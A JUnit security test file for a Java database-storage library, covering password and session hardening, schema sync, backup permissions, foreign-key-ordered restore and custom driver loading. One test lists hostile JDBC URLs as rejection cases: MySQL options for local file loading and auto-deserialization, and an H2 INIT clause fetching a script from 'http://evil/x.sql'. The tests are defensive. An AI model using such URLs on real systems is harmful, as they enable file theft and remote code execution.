package com.kerosenelabs.jingle.orm;

import com.kerosenelabs.jingle.SQLite;
import com.kerosenelabs.jingle.Storage;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.attribute.PosixFileAttributeView;
import java.nio.file.attribute.PosixFilePermission;
import java.time.Duration;
import java.util.List;
import java.util.Map;
import java.util.UUID;

import static org.junit.jupiter.api.Assertions.*;

/**
 * Security and correctness tests for {@link JdbcStorage} and {@link AuthStore}, covering
 * password/session hardening, constraint-preserving sync, FK-ordered JSON restore,
 * JDBC URL validation, and custom {@link ClassLoader} driver loading via HikariCP.
 */
class JdbcStorageSecurityTest {
    /** Temporary directory for test SQLite databases, backups, and driver service files. */
    @TempDir Path dir;

    /**
     * Verifies graceful behavior before schema initialization, password length bounds,
     * safe handling of blank/malformed emails on login, PBKDF2 iteration bounds, and
     * eviction of oldest sessions when exceeding the per-user cap of 32.
     *
     * @throws Exception if database or auth setup fails unexpectedly
     */
    @Test
    void hardensAuthPasswordsSessionsAndMissingTables() throws Exception {
        var model = new Storage.Model("Item", "items", true, List.of(
                new Storage.Column("name", Storage.Type.TEXT, false, false, null, null)));
        try (var storage = new JdbcStorage(dir.resolve("auth_sec.sqlite"), List.of(model))) {
            // Before initialize: graceful false / empty without crashing
            var auth = storage.auth();
            assertFalse(auth.hasUsers());
            assertTrue(auth.authenticate("missing@example.com", "secret-pass").isEmpty());
            assertTrue(auth.findSession("tok").isEmpty());
            assertDoesNotThrow(() -> auth.deleteSession("tok"));

            storage.initialize();
            String tooLong = "x".repeat(AuthStore.MAX_PASSWORD_LENGTH + 1);
            assertThrows(IllegalArgumentException.class, () -> auth.addUser("a@example.com", tooLong, "user"));
            assertThrows(IllegalArgumentException.class, () -> auth.addUser("a@example.com", "", "user"));
            assertTrue(auth.authenticate("a@example.com", tooLong).isEmpty());
            // Blank or malformed emails in authenticate return empty instead of throwing IllegalArgumentException
            assertTrue(auth.authenticate("", "secret-pass").isEmpty());
            assertTrue(auth.authenticate("not-an-email", "secret-pass").isEmpty());

            // Iteration bounds on stored hashes
            assertFalse(AuthStore.verifyPassword("pw", "pbkdf2$10$c2FsdHNhbHRzYWx0$ZGVyaXZlZGRlcml2ZWQ="));
            assertFalse(AuthStore.verifyPassword("pw", "pbkdf2$9999999$c2FsdHNhbHRzYWx0$ZGVyaXZlZGRlcml2ZWQ="));

            var user = auth.addUser("alice@example.com", "strong-password-123", "admin");
            String firstToken = auth.createSession(user, Duration.ofHours(1));
            for (int i = 0; i < 35; i++) {
                auth.createSession(user, Duration.ofHours(2));
            }
            // Earliest session evicted when exceeding per-user cap (32)
            assertTrue(auth.findSession(firstToken).isEmpty());
        }
    }

    /**
     * Verifies that {@link JdbcStorage#sync(boolean)} preserves unique and choice
     * constraints and passes {@link JdbcStorage#validateSchema()}, exports backups with
     * owner-only POSIX permissions, restores child/parent tables in topological FK order,
     * records deleted row snapshots in the audit log, and rejects corrupted foreign keys.
     *
     * @throws Exception if storage or file operations fail unexpectedly
     */
    @Test
    void syncPreservesConstraintsPassesValidateSchemaAndChecksFkOrderOnRestore() throws Exception {
        Path dbFile = dir.resolve("sync_fk.sqlite");
        var company = new Storage.Model("Company", "companies", true, List.of(
                new Storage.Column("name", Storage.Type.TEXT, false, true, null, null)));
        // Alphabetically "activities" < "companies" — tests topological FK order!
        var activityV1 = new Storage.Model("Activity", "activities", true, List.of(
                new Storage.Column("companyId", Storage.Type.UUID, false, false, null, "Company"),
                new Storage.Column("note", Storage.Type.TEXT, false, false, null, null),
                new Storage.Column("legacy", Storage.Type.TEXT, true, false, null, null)));

        String companyId;
        try (var s1 = new JdbcStorage(dbFile, List.of(activityV1, company))) {
            s1.initialize();
            assertDoesNotThrow(s1::validateSchema);
            var createdCompany = (Storage.Result.Row) s1.execute(new Storage.Call(
                    company, Storage.Operation.CREATE, null, Map.of("name", "Acme"), null, 0, "alice"));
            companyId = (String) createdCompany.fields().get("id");
            s1.execute(new Storage.Call(activityV1, Storage.Operation.CREATE, null,
                    Map.of("companyId", companyId, "note", "Call", "legacy", "old"), null, 0, "alice"));
        }

        // v2 retires `legacy` and adds unique + choice column via sync(false)
        var activityV2 = new Storage.Model("Activity", "activities", true, List.of(
                new Storage.Column("companyId", Storage.Type.UUID, false, false, null, "Company"),
                new Storage.Column("note", Storage.Type.TEXT, false, false, null, null),
                new Storage.Column("code", Storage.Type.TEXT, true, true, null, null),
                new Storage.Column("stage", Storage.Type.TEXT, false, false, "open", null, List.of("open", "done"))));
        Path jsonExport = dir.resolve("portable.json");
        try (var s2 = new JdbcStorage(dbFile, List.of(activityV2, company))) {
            // Before sync, validateSchema rejects unsynced drift
            assertThrows(IOException.class, s2::validateSchema);
            s2.sync(false);
            // After sync(false), validateSchema succeeds (BUG-02)!
            assertDoesNotThrow(s2::validateSchema);

            // Unique constraint on synced column is enforced
            s2.execute(new Storage.Call(activityV2, Storage.Operation.CREATE, null,
                    Map.of("companyId", companyId, "note", "Email", "code", "A-1", "stage", "open"), null, 0));
            assertEquals(Storage.Result.Status.CONFLICT, s2.execute(new Storage.Call(
                    activityV2, Storage.Operation.CREATE, null,
                    Map.of("companyId", companyId, "note", "Other", "code", "A-1", "stage", "open"), null, 0)));

            s2.backup(jsonExport);
            if (Files.getFileStore(jsonExport).supportsFileAttributeView(PosixFileAttributeView.class)) {
                var perms = Files.getPosixFilePermissions(jsonExport);
                assertFalse(perms.contains(PosixFilePermission.OTHERS_READ));
                assertFalse(perms.contains(PosixFilePermission.GROUP_READ));
            }
        }

        // Restore into fresh DB with child-before-parent model order, and verify DELETE audit captures prior row
        Path targetDb = dir.resolve("restored.sqlite");
        try (var s3 = new JdbcStorage(targetDb, List.of(activityV2, company))) {
            s3.initialize();
            s3.restore(jsonExport);
            var acts = (Storage.Result.Page) s3.execute(new Storage.Call(
                    activityV2, Storage.Operation.LIST, null, Map.of(), null, 10));
            assertEquals(2, acts.items().size());
            String actId = (String) acts.items().getFirst().get("id");
            assertEquals(Storage.Result.Status.DELETED, s3.execute(new Storage.Call(
                    activityV2, Storage.Operation.DELETE, UUID.fromString(actId), Map.of(), null, 0, "bob")));
            var delAudit = s3.auditLog("Activity", actId, 5).getFirst();
            assertEquals("DELETE", delAudit.operation());
            assertEquals("bob", delAudit.actor());
            assertTrue(delAudit.changesJson().contains("companyId"), delAudit.changesJson());

            // Corrupting FK in JSON backup (only on child row's companyId, leaving Company.id unchanged) is caught by PRAGMA foreign_key_check
            String broken = Files.readString(jsonExport).replace(
                    "\"companyId\" : \"" + companyId + "\"",
                    "\"companyId\" : \"99999999-9999-9999-9999-999999999999\"").replace(
                    "\"companyId\":\"" + companyId + "\"",
                    "\"companyId\":\"99999999-9999-9999-9999-999999999999\"");
            Path brokenFile = dir.resolve("broken.json");
            Files.writeString(brokenFile, broken);
            assertThrows(IOException.class, () -> s3.restore(brokenFile));
        }
    }

    /**
     * Verifies that {@link JdbcStorage#validateJdbcUrl} rejects dangerous MySQL and H2
     * query/init parameters, and that {@link SQLite#get} fails cleanly when
     * {@code JINGLE_SQLITE} is unset.
     *
     * @throws Exception if URL validation or environment checks fail unexpectedly
     */
    @Test
    void rejectsUnsafeJdbcUrlsAndExercisesSqliteKvHelper() throws Exception {
        for (String unsafe : List.of(
                "jdbc:mysql://localhost:3306/app?allowLoadLocalInfile=true",
                "jdbc:mysql://localhost:3306/app?autoDeserialize=true",
                "jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://evil/x.sql'")) {
            assertThrows(IOException.class, () -> JdbcStorage.validateJdbcUrl(unsafe), unsafe);
        }
        Path kv = dir.resolve("kv.sqlite");
        String prev = System.getProperty("jingle.sqlite");
        try {
            // Verify SQLite helper error when JINGLE_SQLITE is unset in current env
            if (System.getenv("JINGLE_SQLITE") == null) {
                assertThrows(IllegalStateException.class, () -> SQLite.get("k"));
            }
        } finally {
            if (prev != null) System.setProperty("jingle.sqlite", prev);
        }
        assertFalse(Files.exists(kv));
    }

    /**
     * Test {@link java.sql.Driver} delegating {@code jdbc:jingleext:} URLs to SQLite so
     * tests can verify custom {@link ClassLoader} driver loading through HikariCP.
     */
    public static final class DelegatingTestDriver implements java.sql.Driver {
        /** Underlying SQLite JDBC driver instance. */
        private final org.sqlite.JDBC delegate = new org.sqlite.JDBC();
        /**
         * Opens a SQLite connection for URLs starting with {@code jdbc:jingleext:}.
         *
         * @param url  target JDBC URL
         * @param info connection properties forwarded to SQLite
         * @return delegated connection, or {@code null} if {@code url} is not accepted
         * @throws java.sql.SQLException if SQLite fails to open the connection
         */
        @Override public java.sql.Connection connect(String url, java.util.Properties info) throws java.sql.SQLException {
            if (!acceptsURL(url)) return null;
            return delegate.connect("jdbc:sqlite:" + url.substring("jdbc:jingleext:".length()), info);
        }
        /**
         * Returns {@code true} for URLs beginning with {@code jdbc:jingleext:}.
         *
         * @param url JDBC URL to inspect
         * @return whether this driver handles the URL
         */
        @Override public boolean acceptsURL(String url) { return url != null && url.startsWith("jdbc:jingleext:"); }
        /**
         * Returns an empty array because this delegating driver defines no custom properties.
         *
         * @param u JDBC URL
         * @param i connection properties
         * @return empty property info array
         */
        @Override public java.sql.DriverPropertyInfo[] getPropertyInfo(String u, java.util.Properties i) { return new java.sql.DriverPropertyInfo[0]; }
        /** {@inheritDoc} */
        @Override public int getMajorVersion() { return 1; }
        /** {@inheritDoc} */
        @Override public int getMinorVersion() { return 0; }
        /** {@inheritDoc} */
        @Override public boolean jdbcCompliant() { return false; }
        /** {@inheritDoc} */
        @Override public java.util.logging.Logger getParentLogger() { return java.util.logging.Logger.getGlobal(); }
    }

    /**
     * Verifies that {@link JdbcStorage} loads an external JDBC driver declared under
     * {@code META-INF/services/java.sql.Driver} from a custom {@link java.net.URLClassLoader}
     * and executes CRUD and schema validation through HikariCP.
     *
     * @throws Exception if service file creation or storage operations fail
     */
    @Test
    void loadsExternalJdbcDriverFromCustomClassLoaderViaHikariPool() throws Exception {
        Path svcFile = dir.resolve("svc/META-INF/services/java.sql.Driver");
        Files.createDirectories(svcFile.getParent());
        Files.writeString(svcFile, DelegatingTestDriver.class.getName() + "\n");
        Path backingDb = dir.resolve("pooled_ext.sqlite");
        var model = new Storage.Model("Widget", "widgets", true, List.of(
                new Storage.Column("label", Storage.Type.TEXT, false, false, null, null)));
        try (var loader = new java.net.URLClassLoader(
                new java.net.URL[]{dir.resolve("svc").toUri().toURL()},
                JdbcStorageSecurityTest.class.getClassLoader());
             var ext = new JdbcStorage("jdbc:jingleext:" + backingDb, "app", "secret", List.of(model), loader)) {
            ext.initialize();
            var created = (Storage.Result.Row) ext.execute(new Storage.Call(
                    model, Storage.Operation.CREATE, null, Map.of("label", "Gear"), null, 0, "alice"));
            assertEquals("Gear", created.fields().get("label"));
            assertDoesNotThrow(ext::validateSchema);
        }
    }
}
